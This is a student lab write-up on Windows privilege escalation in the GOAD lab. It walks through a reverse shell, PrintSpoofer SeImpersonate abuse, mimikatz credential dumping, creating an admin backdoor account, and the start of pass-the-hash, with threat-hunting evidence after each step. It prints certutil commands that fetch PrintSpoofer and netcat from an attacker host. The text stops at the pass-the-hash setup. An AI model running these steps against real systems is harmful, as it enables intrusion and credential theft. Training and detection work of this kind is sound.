# Power is Power

> This labs will provide me with practical experience in post-exploitation privilege escalation techniques in Windows environments. Students start with initial access via a reverse shell or web shell, and progressively work through enumeration, privilege escalation using SeImpersonatePrivilege, hash dumping with mimikatz, and performing pass-the-hash attacks.

> Using the Game of Active Directory (GOAD) as the target lab environment, Iwill learn how real-world attackers exploit misconfigurations, abuse Windows privileges, and pivot within a domain. The lab combines offensive techniques with forensic and detection insights to promote attacker–defender thinking.

## Exploiting SeImpersonatePrivilege to Gain SYSTEM Access

SeImpersonatePrivilege is a Windows privilege that allows processes act as other users following authentication via a connection or token. Threat actors could take advantage of this privilege to escalate privileges and access systems with full escalation that is not intended.

To begin this lab, I started a netcat listener on my Kali VM:

<img width="512" height="177" alt="image" src="https://github.com/user-attachments/assets/0261cd32-e7b3-4649-99a5-994075438dc3" />

I then used the `revshell.ps1` file to begin my reverse shell, as was done in the previous lab. With my reverse shell up, I can now check my user account and current privileges using the below commands:

<img width="881" height="376" alt="image" src="https://github.com/user-attachments/assets/f365c599-02b2-4efe-a7e4-289ed95df3da" />

I am able to see that SeImpersonatePrivilege is enabled through my current privileges. From my attacker system, I ran the following commands:

`certutil -urlcache -split -f "http://10.2.10.116/PrintSpoofer64.exe" C:\Windows\Temp\PrintSpoofer.exe`

<img width="660" height="189" alt="image" src="https://github.com/user-attachments/assets/c231ebfc-9101-412f-9188-89630bef41b1" />

`certutil -urlcache -split -f "http://10.2.10.116/nc64.exe" C:\Windows\Temp\nc.exe`

<img width="663" height="99" alt="image" src="https://github.com/user-attachments/assets/452ca6fe-b347-48c9-a4ff-48bc1491d22d" />

The files have now successfully been added to my Temp folder on SRV02!

<img width="307" height="157" alt="image" src="https://github.com/user-attachments/assets/4763ad99-0911-4a28-9169-feb80d60cc5a" />

> NOTE: I downloaded the two executable files from the Drive resources for this lab at the top of the lab document:)

Now, to exploit impersonation to gain SYSTEM access. I first opened another Kali terminal and started a new Netcat listener:

<img width="225" height="77" alt="image" src="https://github.com/user-attachments/assets/b619c90d-271b-4f5b-aa47-ed055aacc69e" />

Then, I escalated my user's privileges using PrintSpoofer and using it to spawn a new CMD shell, but with escalated privileges. On SRV02, I used the following command:

<img width="867" height="177" alt="image" src="https://github.com/user-attachments/assets/5bafb3dd-a9b3-4f59-8c25-3a779ae6f4c8" />

Going back to Kali and looking at my nc listener, I can see that....

<img width="475" height="204" alt="image" src="https://github.com/user-attachments/assets/1c07e318-0e31-4c3c-8a4d-48a4f4800236" />

I now have a SYSTEM shell >:)

### Threat Hunting

Time to find these events! Moving over to my SVR02 VM, I looked for some events. Below shows the execution of PrintSpoofer/Netcat:

<img width="302" height="303" alt="image" src="https://github.com/user-attachments/assets/b9eb4324-9e75-4d23-8f49-64199781bc52" />

<img width="588" height="345" alt="image" src="https://github.com/user-attachments/assets/758f05b5-1beb-4c11-8cfd-795aec52df82" />

<img width="593" height="300" alt="image" src="https://github.com/user-attachments/assets/4d7ae6c9-59f5-46ff-99b7-c3fd22a3b830" />

<img width="600" height="301" alt="image" src="https://github.com/user-attachments/assets/349f4f92-7177-4bf9-ba7c-db303c40dcf7" />

<img width="540" height="252" alt="image" src="https://github.com/user-attachments/assets/bd402973-2755-4baf-965a-6cdc68c77358" />

<img width="378" height="203" alt="image" src="https://github.com/user-attachments/assets/05cbc049-c6ab-4333-8ec6-b3a7ac5e3471" />

And then the SYSTEM Privilege Escalation:

<img width="595" height="383" alt="image" src="https://github.com/user-attachments/assets/3aa11cfb-681f-4929-9be7-2dfac8318d57" />

## Dumping Hashes using Mimikatz

In this task, I will be using Mimikatz, which is a very well known tool to dump the hashes on our target system and then later on use them to perform lateral movement.

To begin, I uploaded the given mimikatz executable to my target system from Kali:

<img width="618" height="114" alt="image" src="https://github.com/user-attachments/assets/7013ed78-31a7-4d9e-a62a-d7af1d4c96cf" />

In order to dump hashes using **mimikatz**, I have to use the shell that is running under SYSTEM. From there, I started mimikatz and did the following:

<img width="591" height="280" alt="image" src="https://github.com/user-attachments/assets/98a05667-a284-45be-b3bb-076b0ffe1885" />

I was able to find the NTLM hash of my administrators account with an RID of 500:

<img width="373" height="59" alt="image" src="https://github.com/user-attachments/assets/f66c8e8c-817c-4074-b80b-b46a4d7fc1f6" />

Using the command `sekurlsa::logonpasswords`, I was able to find a cleartext password!

<img width="447" height="302" alt="image" src="https://github.com/user-attachments/assets/b8e776d2-94de-4453-bb9b-500583f5d170" />

The next step is to create a user and add it to the administrators group:

<img width="473" height="141" alt="image" src="https://github.com/user-attachments/assets/d2af4330-58f8-41c1-a7ac-feb1afff7c27" />

I added the user to the Remote Desktop Users group the same way and then used xfreerdp to access the server:

<img width="1339" height="648" alt="image" src="https://github.com/user-attachments/assets/d23869ad-ee13-40f3-be08-7ffb59c05f8f" />

Back to finding evidence! On SVR02, I looked for some clues. First, for Hash Dumping:

<img width="558" height="221" alt="image" src="https://github.com/user-attachments/assets/7ed4a405-eaf9-44bd-b0d9-e0a92d8a972d" />

<img width="503" height="246" alt="image" src="https://github.com/user-attachments/assets/48ec0d59-c4cf-45da-8f68-fd8ee4956c4b" />

<img width="490" height="253" alt="image" src="https://github.com/user-attachments/assets/67dd0d36-9613-46fb-a128-b8d2c83350b5" />

<img width="447" height="259" alt="image" src="https://github.com/user-attachments/assets/85edf77b-38bc-4ef6-bf6e-e2c7a5891ea7" />

Then, I looked for New User Creation:

<img width="581" height="359" alt="image" src="https://github.com/user-attachments/assets/358c6b55-1b09-43f3-b3b8-9f92a679ea12" />

<img width="433" height="295" alt="image" src="https://github.com/user-attachments/assets/e7318929-b0ff-4674-b68b-4d2ce26db6f5" />

<img width="489" height="310" alt="image" src="https://github.com/user-attachments/assets/d3d2e5b0-826e-4e98-96a1-3dc924e2fac2" />

## Pass-the-Hash

In this task, I will be using the dumped hashes to perform **pass-the-hash**. I will be using Impacket’s Psexec module and CrackMapExec to run commands remotely using the dumped hashes.

First, I started Zeek and made sure it was listening/capturing network traffic:

